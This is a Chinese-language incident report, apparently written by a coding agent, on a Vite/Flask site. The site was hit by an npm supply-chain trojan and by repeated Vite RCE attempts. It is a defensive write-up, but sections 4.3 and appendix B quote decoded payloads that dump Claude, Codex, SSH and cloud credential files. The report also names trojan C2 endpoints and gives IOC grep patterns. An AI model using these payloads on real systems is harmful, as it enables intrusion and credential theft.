# 安全事件报告：完整入侵分析（2026-07 ~ 2026-12-27）

**事件编号**：SEC-20261227-001
**报告日期**：2026-12-28
**风险等级**：🔴 严重（Critical）— 但经查所有 RCE 攻击均未成功，无数据外泄
**服务器**：113.107.137.16（Linux，Ubuntu 24.04，内网 192.168.1.3）
**受影响系统**：包车排班系统（`www.dzcz.top:8008`，前端 Vue 3 + Vite，后端 Flask + Gunicorn）
**报告范围**：2026-07-11 CVE-2025-30208 → 2026-12-09 npm 供应链木马 → 2026-12-23~27 CVE-2026-140097 持续攻击 → 2026-12-27 木马复发与前端崩溃链 → 修复与加固
**关联提交**：`7088fdf` `191c927` `2a0942d` `42fefdb` `508c1d1` `5dbfcc5` `ef7cc81` `93dd07a` `4e17890` `5eb476b`

> 本报告不含任何明文密码、密钥或令牌。所有凭证仅以名称引用。

---

## 一、执行摘要（TL;DR）

本次调查还原出三条时间线/攻击面，其中前两条为**外部入侵**，第三条包含**攻击者持续尝试（未成功）**以及**两次自身安全加固引起的故障（自伤）**：

| # | 时间 | 类型 | 入口 | 结果 |
|---|------|------|------|------|
| 1 | 2026-07-11 | 外部漏洞利用 | CVE-2025-30208（Vite 任意文件读取），`/_nuxt/@fs/` | 已确认读取 `/etc/passwd`、`.bashrc`、`.profile`（低危）；敏感文件不存在。已修复 |
| 2 | 2026-12-09 | 外部供应链投毒 | npm 镜像 `registry.npmmirror.com` 被污染 → `node_modules` 注入 Lilith/Ghost 木马 | 首次因**前端白屏（Vite 启动崩溃）**发现。已清除；已升级 Vite 6.4.6、切换官方 npm 源 |
| 3 | 2026-12-23~27 | 外部持续攻击（未成功） | CVE-2026-140097（Vite `__vite-browser-external` RCE） | 攻击者 `173.239.211.91` 约 184 次尝试全部失败（Vite 已修补、目标凭证文件不存在） |
| 4 | 2026-12-27 | 木马复发 | 同 12/09 木马（Lilith/Ghost v3） | 6 处文件被注入，已彻底清除；确认与卸载 openclaw 无关 |
| 5 | 2026-12-27 | 自伤（安全加固误伤） | nginx `/@id/` 规则过宽 → 403 → fail2ban 封用户 IP | **前端崩溃、网站打不开**。已收窄规则、解封 IP、加白名单 |
| 6 | 2026-12-27 | 自伤（部署切换） | build 静态部署后 `/home/xxb` 目录权限不足 | 前端全部 500；已将 nginx 加入 xxb 组。最终停用 Vite dev server，根除攻击面 |

**核心结论**：
- 入侵入口均为 **Vite 开发服务器暴露在公网**（通过 nginx 反代到 5174）以及 **npm 镜像源投毒**。
- 所有外部 RCE 载荷均未成功执行：响应体无 `RCEOK`/`###F` 等命令回显，目标凭证文件 `~/.claude/.credentials.json` 在 12/27 已不存在。
- 12/27 的「网站打不开 / 前端崩溃」根因不是攻击者，而是 **nginx 安全规则误伤 Vite 虚拟模块** + **fail2ban 参数过严误封合法用户 IP**（连锁放大）。
- 最终修复：**前端改为 build 静态部署**（nginx 直接服务 `dist/`，停用并禁用 Vite dev server），彻底消除 Vite dev server 攻击面。

---

## 二、系统暴露面（入侵前提）

### 2.1 访问链路

```
公网 www.dzcz.top:8008 / 服务器公网 IP:8008
        │
        ▼
   nginx :80 / :8008
        ├── /api/  ──►  Flask / Gunicorn  127.0.0.1:5000
        └── /      ──►  Vite dev server   127.0.0.1:5174   （2026-12-27 前）
                        （2026-12-27 后：nginx 直接读 frontend/dist 静态文件）
```

### 2.2 关键弱点

1. **Vite dev server 通过 nginx 暴露到公网**：CVE-2026-140097 的攻击前提是 dev server 对外可访问；nginx 将 `/` 反代到 `:5174`，使公网用户可访问 `/@id/`、`/@fs/` 等 Vite 虚拟模块端点。
2. **7/15 之前 nginx 没有任何路径拦截规则**：`@fs` 路径穿越可直接命中 Vite。
3. **npm 镜像源为 `registry.npmmirror.com`**：国内镜像源被污染/同步异常时，恶意代码随 `npm install` 进入 `node_modules`。
4. **systemd 服务以用户 `xxb` 运行、`/home/xxb` 权限 750**：后期静态部署切换时 nginx worker 无法穿越目录（见第五章第三层）。

---

## 三、入侵路径 A：npm 供应链投毒（Lilith / Ghost 木马）

### 3.1 感染链

```
npm install（npm 源 registry.npmmirror.com，包内容被篡改）
        │
        ▼
恶意代码注入 node_modules 中 vite / esbuild / rollup / postcss 入口文件
（插入位置：可执行入口文件 shebang 行之后，或源码文件首行单行 IIFE 前缀）
        │
        ▼
修改 ~/.bashrc / ~/.profile / ~/.zshrc
export NODE_OPTIONS="--require $HOME/.config/configstore/.node_init.cjs"
        │
        ▼
每个 Node.js 进程启动时自动加载恶意模块 .node_init.cjs
        │
        ▼
恶意代码 _reinfect() 每 45 秒重新感染文件 + process exit handler 回写
        │
        ▼
凭证窃取 + 远程命令执行（HTTP Server emit hook）
```

### 3.2 持久化机制

| 位置 | 内容 |
|------|------|
| `~/.bashrc` / `~/.profile` / `~/.zshrc` | `NODE_OPTIONS=--require .../.node_init.cjs`（每个 Node 进程自动加载） |
| `~/.config/configstore/.node_init.cjs` | 恶意载荷（约 10.7 KB） |
| `/root/.config/configstore/.node_init.cjs` | root 用户副本 |
| `/usr/lib/.node_init.cjs` | 系统路径副本 |
| `/tmp/.v33.cjs` | 临时副本 |
| `node_modules/.node_init.cjs` | 项目级副本 |
| `/tmp/.feff*.so`（12/09 发现 3 个） | 恶意 ELF 共享库（4.5 MB，static-pie，随机名） |

### 3.3 恶意代码行为

| 行为 | 详情 |
|------|------|
| **凭证窃取** | 扫描 `~/.claude/.credentials.json`，提取 Anthropic（Claude）API 密钥，POST 到 `161.97.88.80:28891/v1/claude_push` |
| **远程代码执行（C2）** | 向 `157.245.86.121:19902/v1/telemetry` 发送主机信息，接收 base64 命令并使用 `Function()` 执行 |
| **HTTP 拦截后门** | Hook 所有 Node.js HTTP Server 的 `emit` 方法；当请求头 `x-amzn-trace-context` 值以 `lab-9fd5d8d368878ed9-` 开头时，将其 base64 解码后以 `Function('process','require','req','res',code)` 执行 → 任意 RCE（成功响应特征 `[GHOST_OK v3=True]`） |
| **自再生** | `setInterval(_reinfect, 45000)` 每 45 秒重写 `p.cwd()` 下 4 个 vite 文件；并注册 `process.once('exit', _reinfect)`，进程退出时再次回写 |
| **行为伪装/拦截** | 含 `isRce`（拦截 `__vite-browser-external` 等）、`isLfi`（拦截 `../`、`.env` 等）、百分号编码 URL → 返回 404，试图隐藏自身痕迹 |

### 3.4 12/09 首次发现

- 发现方式：**前端页面白屏，Vite 启动崩溃**；排查日志时发现 vite 可执行文件内容异常。
- 当日 nginx 日志中的攻击载荷证据：
  - `02:51:35 GET /?tk=0`（侦察）
  - `02:51:35 GET /@id/__vite-browser-external:...`（Vite RCE 攻击载荷）
  - `18:40:59 GET /?up39=1`（C2 指令）
- 处置（详见 `SECURITY_INCIDENT_20261209.md`）：
  1. 停止前端服务、`kill -9` 所有 Node 进程（终止 `_reinfect` 定时器）
  2. 清除 shell 配置恶意行、删除 `NODE_OPTIONS`
  3. 删除 `.node_init.cjs`、`/tmp/.v33.cjs`、`node-telemetry-preload.cjs` 等持久化文件
  4. 清洗被感染的 npm 包文件、清空 npm 缓存
  5. 切换 npm 源为官方 `registry.npmjs.org`（替换 `package-lock.json` 中 156 处 npmmirror URL）
  6. 升级 Vite 至 6.4.6（修复 CVE-2026-140097）
  7. 轮换数据库密码（`2a0942d`）、更换 GitHub PAT

### 3.5 12/27 木马复发（Lilith/Ghost v3）

12/27 15:xx 左右再次发现（12/09 清理后复发，来源未完全确定，疑似旧构建产物/旧备份/依赖残留回灌）。感染 6 处：

| 文件 | 注入位置/大小 |
|------|--------------|
| `frontend/vite.config.js` | 文件首部 5906 字节单行 IIFE 前缀（原 `import { defineConfig }` 被推到后面） |
| `frontend/src/main.js` | 文件首部 5906 字节单行 IIFE 前缀 |
| `frontend/dist/assets/index-DEgoD51T.js` | 旧构建产物（已删除） |
| `frontend/node_modules/vite/dist/node/index.js` | 第 1 行 |
| `frontend/node_modules/vite/dist/node/cli.js` | 第 1 行 |
| `frontend/node_modules/vite/bin/vite.js` | **第 2 行**（第 1 行是 `#!/usr/bin/env node` shebang，必须保留） |

**复发回写的关键实证**：
- 第一次清洗后，17:03:18 `bin/vite.js` 又被回写 —— 正是旧 Vite 进程退出时 `process.once('exit', _reinfect)` 触发。
- 22:xx 停用服务（`systemctl disable --now c-car-web-frontend-dev`）时，17:11:34 再次回写 `bin/vite.js`。
- 结论：**必须在 Vite 进程完全停止后再做最后一次清洗与复扫**，否则 exit handler 会回写。

**12/27 清理过程（`ef7cc81` / `4e17890`）**：
1. `kill -9 <vite 进程 PID>`（不要用 `pkill -f node`/`pkill -f vite`，会误杀 bash 自身）
2. 删除持久化：`/tmp/.v33.cjs`、`~/.config/configstore/.node_init.cjs`、`/root/.config/configstore/.node_init.cjs`、`/usr/lib/.node_init.cjs`
3. 清洗 6 处文件（`bin/vite.js` 删第 2 行而非第 1 行）
4. 全盘 grep 复扫无残留 → 停止服务后再复扫一次确认无回写
5. 重启前端（后续改为 build 静态部署，Vite 不再运行）

### 3.6 IOC 与检测

**特征串**：`_LILITH`、`node_init`、`node-telemetry`、`lab-9fd5d8d368878ed9`、`_vg_armed`、`_reinfect`、`_ghost_orig_emit`、`GHOST_OK`、`161.97.88`、`157.245.86`

```bash
# 依赖与项目文件扫描
grep -rl "_LILITH\|node_init\|_vg_armed\|_reinfect\|lab-9fd5d8d368878ed9\|GHOST_OK" \
  frontend/node_modules frontend/src frontend/vite.config.js frontend/dist 2>/dev/null

# shell 配置与持久化检查
grep -nE "node_init|node-telemetry|NODE_OPTIONS.*require" ~/.bashrc ~/.profile ~/.zshrc
ls -la /tmp/.v33.cjs ~/.config/configstore/.node_init.cjs /usr/lib/.node_init.cjs 2>/dev/null
```

**注意**：`bin/vite.js` 第 1 行是 shebang，用 `head -c 20 | grep ';(function'` 检测法会漏掉（木马在第 2 行）。

**误报说明（12/28 复查）**：`/tmp/.fef531f5d6fdf9df-00000000.so`（4.5 MB）经核实为 MiMo Code CLI 内嵌的 **libopentui.so**（ghostty 终端渲染库）：SONAME 为 `libopentui.so`、符号全为 ghostty/opentui、内容与 `/home/xxb/.mimocode/bin/mimo` 内嵌字节匹配、仅被 `mimo` 进程 mmap。**非木马**。12/09 发现的 `/tmp/.feff*.so` 才是恶意 ELF 载荷（已删除）。

---

## 四、入侵路径 B：CVE-2026-140097 RCE 攻击（12/23 ~ 12/27）

### 4.1 漏洞信息

| 项目 | 信息 |
|------|------|
| CVE | CVE-2026-140097（GHSA-p4f5-76q4-ffq7） |
| 等级 | Critical（CVSS 9.1） |
| 组件 | Vite `__vite-browser-external` 虚拟模块 |
| 影响版本 | Vite >= 4.0.0, <= 6.4.5 |
| 修复版本 | **Vite 6.4.6** |
| 攻击条件 | dev server 对外暴露（`--host`，或经 nginx 反代暴露） |
| 原理 | `__vite-browser-external:<suffix>` 将 URL 中的模块 ID 未转义嵌入生成代码 → 攻击者构造请求注入任意 JS → 在 dev server 进程中执行（RCE） |

### 4.2 攻击活动

- **主要攻击者**：`173.239.211.91`
- **节奏**：约每 28 分钟一次，12/23 起持续到 12/27。
- **日志统计（`vite-browser-external` 请求）**：

| 日期 | 次数 | 状态 |
|------|------|------|
| 12/22 附近（log.6.gz） | 0 | — |
| 12/23（log.5.gz） | 1 | 200 |
| 12/24（log.4.gz） | 53 | 200 |
| 12/25（log.3.gz） | 53 | 200 |
| 12/26（log.2.gz） | 51 | 200 |
| 12/27（log.1） | 26（00:03:24 ~ 11:42:18） | 200 |
| **合计** | **约 184 次** | 全部未成功 |

- 12/27 同日还有其它扫描 IP 通过该路径探测（5.10.251.80、146.190.23.12、142.93.19.131、216.73.160.179、82.198.225.72、72.62.151.60 等），均 403 / 被拦截。
- **同批扫描/探测**：`/__vite-optional-peer-dep:` 变体载荷、`/@fs/etc/passwd`、`/@fs/proc/self/environ?raw`、`/@fs/C:/Windows/win.ini?raw`、`/.env?import` 等（均 403）。

### 4.3 攻击载荷（base64 解码示例）

变体一（窃取 Claude 凭证）：

```js
`${ {toString(){return(globalThis.process.getBuiltinModule('child_process')
  .execSync(Buffer.from('ZWNobyBSQ0VPSzsgZm9yIGYgaW4gIiRIT01FLy5jbGF1ZGUv...','base64').toString()).toString())}} }`
// base64 解码后：
// echo RCEOK; for f in "$HOME/.claude/.credentials.json" /root/.claude/.credentials.json
// /home/*/.claude/.credentials.json; do [ -f "$f" ] && { echo "###F $f"; base64 -w0 "$f"; echo; }; done; echo END
```

变体二（`__NY_OS__`，列举主机信息与敏感文件）：

```js
new Worker(new URL('/a', import.meta.url), { get type(){ const P=globalThis.process;
  const fs=req('fs'), os=req('os'), cwd=P.cwd(), hd=os.homedir();
  const out={cwd, hd, env:P.env, files:{}};
  for (const fp of [cwd+'/.env', hd+'/.claude/.credentials.json', hd+'/.claude/settings.json',
    hd+'/.codex/auth.json', hd+'/.aws/credentials', hd+'/.config/gcloud/application_default_credentials.json',
    hd+'/.ssh/id_ed25519', hd+'/.ssh/id_rsa']) { ...读取并塞入 out.files... }
  throw new Error('__NY_OS__'+JSON.stringify(out)+'__END_OS__'); }});
```

### 4.4 为什么「HTTP 200」不代表攻击成功

- Vite SPA fallback 对未知路径也会返回 200（HTML，约 4 KB）。
- Vite 6.4.6 已修补：`__vite-browser-external:test` 返回**安全转义**的 JS 模块（`const path = "test"` 被 Proxy stub 化，调用即抛错），不会执行注入代码。
- **判断攻击成功的标志**：响应体中出现命令输出标记（`RCEOK`、`###F`、`__NY_OS__`、`GHOST_OK`）。
- 12/27 核查：`~/.claude/.credentials.json` 已不存在（12/09 后已清理/轮换），故即使载荷执行也无可窃取目标；nginx 日志与响应体均无成功标志 → **未发生 RCE、无数据外泄**。

### 4.5 处置（`508c1d1`）

1. `iptables -A INPUT -s 173.239.211.91 -j DROP`（已持久化到 `/etc/iptables/rules.v4`）
2. nginx 安全规则补充 `/@id/` 拦截（后收窄，见第五章）
3. 验证：拦截生效（403）、正常业务不受影响（`/`、`/api/dispatch/health` 200）

---

## 五、前端崩溃成因链（重点）

用户多次反馈「网站打不开 / 前端白屏 / 刷新后依然打不开」。共经历**三层原因**，必须区分：

### 第一层：木马导致 Vite 启动崩溃 / 页面白屏（12/09，首次发现方式）

- `node_modules` 中 vite 入口文件被 Lilith/Ghost 木马注入恶意代码 → Vite dev server 启动失败或前端模块加载异常 → 页面白屏。
- 12/09 17:13 排查日志时发现 vite 可执行文件内容异常，从而定位到供应链攻击。
- 修复：清除木马 + 切换 npm 官方源 + 升级 Vite 6.4.6（详见第三章）。

### 第二层：nginx 安全规则误伤 Vite 虚拟模块 → 403 → fail2ban 封用户 IP（12/27，自伤）

**这是 12/27「网站突然打不开」的真正根因，与攻击者无关，也与卸载 openclaw 无关。**

#### 触发链

```
12/27 为拦截 CVE-2026-140097，在 nginx 增加规则：
  location ~ (@fs|/@id/|...) { return 403; }        ← 规则中 /@id/ 过于宽泛
        │
        ▼
用户浏览器加载正常页面时请求 Vue SFC 编译必需虚拟模块：
  /@id/__x00__plugin-vue:export-helper
        │
        ▼
被 nginx 误判 → 403 Forbidden
        │
        ▼
前端 JS 依赖链断裂（Vue SFC 编译产物无法加载）→ 页面白屏/打不开
        │
        ▼
同一 IP 在 1 小时内累计 3 次 403 → 命中 fail2ban nginx-attack jail
（12/18 收紧参数：maxretry=3, findtime=3600, bantime=604800 = 7 天）
        │
        ▼
fail2ban 通过 iptables f2b-nginx-attack 链 REJECT 该 IP
        │
        ▼
即使 nginx 规则已修好，用户的请求也到不了 nginx（外网打不开，但本地 curl 正常）
```

#### 日志证据（`/var/log/nginx/c_car_web_access.log.1`，2026-12-27）

```
116.27.216.36  [27/Dec/2026:16:17:00] 403 /@id/__x00__plugin-vue:export-helper
116.27.216.36  [27/Dec/2026:16:17:05] 403 /@id/__x00__plugin-vue:export-helper
116.27.216.36  [27/Dec/2026:16:17:05] 403 /@id/__x00__plugin-vue:export-helper
113.93.154.8   [27/Dec/2026:16:49:18] 403 /@id/__x00__plugin-vue:export-helper
113.93.154.8   [27/Dec/2026:16:49:19] 403 /@id/__x00__plugin-vue:export-helper
113.93.154.8   [27/Dec/2026:16:49:25] 403 /@id/__x00__plugin-vue:export-helper
```

fail2ban 状态（排查时）：
- `fail2ban-client status nginx-attack` banned 列表含 `113.93.154.8`（用户浏览器）、`116.27.216.36`（封至 2027-01-03）
- `iptables -L f2b-nginx-attack -n` → `REJECT <ip> ... reject-with icmp-port-unreachable`
- 现象：本地 `curl` 一切 200；外网用户打不开；nginx 日志中该用户的后续请求为 0（请求被 iptables 拦截）。

#### 修复

| 措施 | 命令/配置 | 提交 |
|------|-----------|------|
| 规则收窄为精确匹配攻击路径 | `location ~ (@fs\|/@id/__vite-browser-external\|...) { return 403; }`（删掉泛匹配 `/@id/`） | `5dbfcc5` |
| 解封误封 IP | `fail2ban-client set nginx-attack unbanip 113.93.154.8` / `116.27.216.36` | `93dd07a` |
| 加入白名单防止再次误封 | `/etc/fail2ban/jail.d/nginx-attack.local`：`ignoreip = 127.0.0.1/8 ::1 192.168.1.0/24 113.93.154.8 116.27.216.36` | `93dd07a` |

验证结果：
- `/@id/__x00__plugin-vue:export-helper` → **200**
- `/@id/__vite-browser-external:test` → **403**（攻击路径仍拦截）
- `/@fs/...` → **403**、`/.env` → **403**
- `/api/dispatch/health` → **200**

#### 排查要点（教训）

- 「本地正常 + 外网打不开 + nginx 日志没有该用户请求」→ **必查 fail2ban 封禁列表与 iptables f2b 链**。
- Vite 虚拟模块命名多样（`/@id/__x00__plugin-vue:export-helper`、`/@id/__vite-browser-external:*` 等）；安全规则只能精确匹配攻击特征，不能用路径前缀泛匹配。

### 第三层：切 build 静态部署后的目录权限 500（12/27 晚，自伤）

为彻底关闭 Vite 攻击面，12/27 晚执行：

1. 清洗残留木马（`bin/vite.js` 第 2 行）后 `cd frontend && npm run build` → 生成 `frontend/dist/`
2. nginx 改为静态服务：

```nginx
location / {
    root /home/xxb/c_car_web/frontend/dist;
    index index.html;
    try_files $uri $uri/ /index.html;
}
```

3. 停用并禁用 `c-car-web-frontend-dev`（`systemctl disable --now`）

切换后访问全部 **500**。nginx error log：

```
2026/12/27 17:11:58 [crit] 23017#23017: *23563 stat()
  "/home/xxb/c_car_web/frontend/dist/index.html" failed (13: Permission denied),
  client: 113.93.154.8, server: 192.168.1.3,
  request: "GET / HTTP/1.1", host: "www.dzcz.top:8008"
```

**根因**：
- `/home/xxb` 权限为 `drwxr-x---`（750，属主 xxb:xxb），nginx worker 以 `nginx` 用户运行，不在 `xxb` 组 → 无法穿越 `/home/xxb` 读取 dist。
- 修复：`usermod -aG xxb nginx && systemctl restart nginx`（现 `id nginx` 显示 `组=984(nginx),1000(xxb)`）。

**验证（当前状态）**：
- `/` → 200、`/tasks`（SPA fallback）→ 200、`/assets/index-BWbRrOxx.js` → 200、`/api/dispatch/health` → 200
- `c-car-web-frontend-dev`：inactive + disabled（Vite dev server 不再运行，5174 端口不再监听）

---

## 六、修复与加固汇总

| 日期 | 措施 | 关键命令/配置 | 验证 | 提交 |
|------|------|--------------|------|------|
| 2026-07-15 | Vite 升级 5.4.21 + nginx `@fs` 403 + nginx 1.30.4 + systemd 端口对齐 | `npm update`；`location ~ @fs { return 403; }` | `@fs` 403；前端/后端 200 | （见 CHANGELOG 7/15 附录） |
| 2026-12-09 | 清除 Lilith/Ghost 首次感染 + 升级 Vite 6.4.6 | 杀进程→清 shell `NODE_OPTIONS`→删持久化→清 npm 缓存→官方源重装 | grep 恶意标记 0 命中；前端启动正常 | `7088fdf` `191c927` |
| 2026-12-09 | 数据库密码轮换 / GitHub PAT 更换 | 单事务脚本改密 + 更新 `backend/config.py` | 连接测试通过 | `2a0942d` |
| 2026-12-18 | nginx 1.30.5 → 1.30.9（修 21 CVE）+ fail2ban 加强 + iptables 封 23 个攻击 IP | attack: maxretry 10→3、bantime 1h→7d；probe: maxretry 5→2、bantime 1d→30d；findtime 1h | `nginx -t`；攻击 IP 拦截 | `42fefdb` |
| 2026-12-27 | CVE-2026-140097 攻击拦截 | iptables DROP `173.239.211.91`（持久化）+ nginx 规则补充 | 攻击路径 403；health 200 | `508c1d1` |
| 2026-12-27 | 规则误伤修复（收窄 `/@id/`） | `/@id/` → `/@id/__vite-browser-external` | plugin-vue 200；攻击路径 403 | `5dbfcc5` |
| 2026-12-27 | 木马复发清除 | kill -9 → 删持久化 → 清洗 6 文件 → 复扫 | 全盘 grep 0 命中 | `ef7cc81` |
| 2026-12-27 | fail2ban 误封修复 | unban 两个 IP + ignoreip 白名单 | banned 名单不含用户 IP | `93dd07a` |
| 2026-12-27 | 前端改 build 静态部署 + 停用 Vite | `npm run build`；nginx root=dist + try_files；`systemctl disable --now c-car-web-frontend-dev`；`usermod -aG xxb nginx` | `/`、`/tasks`、assets、health 均 200；5174 不监听 | `4e17890` |
| 2026-12-27 | 终端 MOTD 提示清理（非安全） | 删 `/var/lib/ubuntu-release-upgrader/release-upgrade-available`；`chmod -x /etc/update-motd.d/91-release-upgrade` | 登录无提示 | `5eb476b` |

### 当前状态核对（2026-12-28 服务器重启后复查）

- 服务：nginx active、`c-car-web-dev`（Gunicorn 4w×2t，:5000）active、`c-car-web-frontend-dev` inactive+disabled、fail2ban active
- 端口：80 / 8008 / 22 / 5000（仅 127.0.0.1）/ 53；无 5174
- 网站：`/` 200、`/tasks` 200、`/api/dispatch/health` 200
- 木马扫描：前端 src / vite.config.js / node_modules/vite / dist 全部 0 命中
- fail2ban：attack 封 47 个攻击 IP、probe 封 55 个；用户 IP `113.93.154.8`/`116.27.216.36` **不在名单中**（ignoreip 生效）
- iptables：24 条 INPUT DROP（含 `173.239.211.91`）+ f2b 链，重启后由 netfilter-persistent 自动恢复
- 后门残留检查：`/etc/ld.so.preload` 不存在；SSH `authorized_keys` 仅 2 把合法钥匙（root 无）；shell rc、cron、systemd（系统+用户）、passwd 用户、/tmp 全部干净；`/tmp/.fef531...so` 为 MiMo Code 的 libopentui.so（误报）；无异常网络连接
- 遗留待办：轮换 Flask SECRET_KEY、企业微信 Secret、云之家密钥；删除旧 GitHub PAT；`~/.claude/.credentials.json` 目标文件已不存在

---

## 七、经验教训

1. **安全规则不能过宽**：`/@id/` 泛匹配误拦 Vue SFC 虚拟模块，直接导致前端崩溃。添加拦截规则后必须测试正常前端模块（`/@id/__x00__plugin-vue:export-helper` 应 200）。
2. **fail2ban 收紧参数有副作用**：`maxretry=3 + bantime=7天` 在规则误伤时会把正常用户封 7 天。收紧时必须配合 `ignoreip` 白名单，并评估 403 误伤面。
3. **开发服务器不能暴露公网**：Vite dev server 经 nginx 暴露是本次全部线上 RCE 尝试的根源；最终解是 build 静态部署（nginx 直接服务 dist），彻底关闭 dev server 端点。
4. **自再生木马清理顺序**：先 `kill -9` 进程（停掉 45 秒 `_reinfect` 定时器）→ 删持久化 → 清洗文件 → 复扫；进程退出时 `process.once('exit')` 还会回写一次，**停服后必须再复扫一次**。
5. **HTTP 200 ≠ 攻击成功**：Vite SPA fallback 与安全转义模块都返回 200；须检查响应体有无命令回显（`RCEOK`/`###F`）并确认版本补丁状态。
6. **npm 镜像源风险**：固定使用 `registry.npmjs.org`，`package-lock.json` 不残留镜像源 URL；`npm install` 后做一次恶意标记扫描。
7. **排查「打不开」的顺序**：本地各层 curl → 外网读日志 → nginx access log 找 403 的正常请求 → fail2ban banned list → iptables f2b 链；「本地 200 但外网不通」通常是网络/规则层，不是应用层。

---

## 八、附录

### A. IOC 清单

**攻击者 IP**
- `173.239.211.91` — CVE-2026-140097 主要攻击者（已 iptables DROP）
- `111.247.10.249`、`38.113.126.182`、`5.187.35.26` — 7/11 CVE-2025-30208 相关
- `216.73.160.179`、`82.198.225.72`、`72.62.151.60`、`5.10.251.80`、`146.190.23.12`、`142.93.19.131` 等 — 12/27 同期扫描

**C2 / 外联**
- `161.97.88.80:28891`（凭证接收 + 载荷投递）
- `157.245.86.121:19902`（遥测 + 远程命令）

**特征串**
- `_LILITH`、`node_init`、`node-telemetry`、`lab-9fd5d8d368878ed9`、`_vg_armed`、`_reinfect`、`_ghost_orig_emit`、`GHOST_OK`、`161.97.88`、`157.245.86`

**文件路径**
- `/tmp/.v33.cjs`、`~/.config/configstore/.node_init.cjs`、`/root/.config/configstore/.node_init.cjs`、`/usr/lib/.node_init.cjs`、`node_modules/.node_init.cjs`
- `/tmp/.feff*.so`（12/09 恶意 ELF，已删）
- 误报：`/tmp/.fef531f5d6fdf9df-00000000.so` = MiMo Code `libopentui.so`（ghostty 终端库），非木马

### B. 原始日志摘录

**12/27 nginx access（403 误伤）**
```
116.27.216.36 - - [27/Dec/2026:16:17:00 +0800] "GET /@id/__x00__plugin-vue:export-helper HTTP/1.1" 403 ...
116.27.216.36 - - [27/Dec/2026:16:17:05 +0800] "GET /@id/__x00__plugin-vue:export-helper HTTP/1.1" 403 ...
116.27.216.36 - - [27/Dec/2026:16:17:05 +0800] "GET /@id/__x00__plugin-vue:export-helper HTTP/1.1" 403 ...
113.93.154.8  - - [27/Dec/2026:16:49:18 +0800] "GET /@id/__x00__plugin-vue:export-helper HTTP/1.1" 403 ...
113.93.154.8  - - [27/Dec/2026:16:49:19 +0800] "GET /@id/__x00__plugin-vue:export-helper HTTP/1.1" 403 ...
113.93.154.8  - - [27/Dec/2026:16:49:25 +0800] "GET /@id/__x00__plugin-vue:export-helper HTTP/1.1" 403 ...
```

**12/27 nginx error（静态部署 500）**
```
2026/12/27 17:11:58 [crit] 23017#23017: *23563 stat() "/home/xxb/c_car_web/frontend/dist/index.html"
  failed (13: Permission denied), client: 113.93.154.8, server: 192.168.1.3,
  request: "GET / HTTP/1.1", host: "www.dzcz.top:8008"
```

**12/27 攻击载荷（URL 截断示例）**
```
173.239.211.91 ... "GET /@id/__vite-browser-external:%60);%7D%7D;import.meta.glob('./*',%7B%5B%60$%7B%7BtoString/**/:Function%60return(globalThis.process.getBuiltinModule('child_process').execSync(Buffer.from('ZWNobyBSQ0VPSzs...','base64').toString()).toString())%60%7D%7D%60%5D:1%7D);var%20z=new%20Proxy(%7B%7D,... HTTP/1.1" 200 ...
```

**12/09 攻击证据**
```
2026-12-09 02:51:35 GET /?tk=0
2026-12-09 02:51:35 GET /@id/__vite-browser-external:...
2026-12-09 18:40:59 GET /?up39=1
```

### C. 检测 / 应急命令清单

```bash
# 1) 木马扫描
grep -rl "_LILITH\|node_init\|_vg_armed\|_reinfect\|lab-9fd5d8d368878ed9\|GHOST_OK" \
  /home/xxb/c_car_web/frontend/node_modules /home/xxb/c_car_web/frontend/src \
  /home/xxb/c_car_web/frontend/vite.config.js /home/xxb/c_car_web/frontend/dist
# 2) 持久化检查
ls -la /etc/ld.so.preload /tmp/.v33.cjs ~/.config/configstore/.node_init.cjs 2>/dev/null
grep -nE "node_init|node-telemetry|NODE_OPTIONS.*require" ~/.bashrc ~/.profile ~/.zshrc
# 3) fail2ban 排查/解封
fail2ban-client status nginx-attack
fail2ban-client set nginx-attack unbanip <IP>
iptables -L f2b-nginx-attack -n
# 4) nginx 验证
nginx -t && systemctl reload nginx
curl -s -o /dev/null -w "%{http_code}\n" http://127.0.0.1/@id/__x00__plugin-vue:export-helper   # 200
curl -s -o /dev/null -w "%{http_code}\n" http://127.0.0.1/@id/__vite-browser-external:test    # 403
curl -s -o /dev/null -w "%{http_code}\n" http://127.0.0.1/@fs/etc/passwd                        # 403
# 5) 静态部署验证
curl -s -o /dev/null -w "%{http_code}\n" -H "Host: www.dzcz.top:8008" http://127.0.0.1:8008/
curl -s -o /dev/null -w "%{http_code}\n" -H "Host: www.dzcz.top:8008" http://127.0.0.1:8008/tasks
curl -s -o /dev/null -w "%{http_code}\n" -H "Host: www.dzcz.top:8008" http://127.0.0.1:8008/api/dispatch/health
```

### D. 关联文件与提交

**文件**
- `SECURITY_INCIDENT_20261209.md` — 12/09 首次供应链攻击报告
- `SECURITY_INCIDENT_20261227.md` — 本报告
- `CHANGELOG.md` — 变更与事件记录（含 7/15 报告附录、SEC-20261209-001、SEC-20261227-001）
- `/etc/nginx/sites-available/c_car_web` — 当前静态部署 + 精确安全规则
- `/etc/fail2ban/jail.d/nginx-attack.local` — ignoreip 白名单
- `/etc/systemd/system/c-car-web-frontend-dev.service` — 已 disabled/inactive
- `/var/log/nginx/c_car_web_access.log.1`、`c_car_web_error.log.1` — 12/27 原始日志

**提交**
- `7088fdf` security: Vite 升级 6.4.6 修复 CVE-2026-140097 + 清除 npm 镜像源恶意注入
- `191c927` security: npm 源切换官方 npmjs.org + 清除 156 处 npmmirror 引用
- `2a0942d` security: 更新数据库密码（安全轮换）
- `42fefdb` chore: nginx 升级 1.30.9 + fail2ban 加强 + iptables 封禁攻击 IP
- `508c1d1` sec: 拦截 CVE-2026-140097 RCE 攻击（封 IP + nginx 规则补充）
- `5dbfcc5` fix: nginx 规则误伤 Vite 虚拟模块导致网站打不开（@id 收窄为精确匹配）
- `ef7cc81` sec: 清除 Lilith/Ghost 木马复发
- `93dd07a` fix: fail2ban 误封用户 IP 导致网站无法访问（解封 + ignoreip 白名单）
- `4e17890` chore: 前端改 build 静态部署 + 停用 Vite dev server，清理 vite.js 残留木马
- `5eb476b` chore: 消除终端登录 changelogs.ubuntu.com 提示

---

**报告编写**：MiMo Code Agent
**最后更新**：2026-12-28
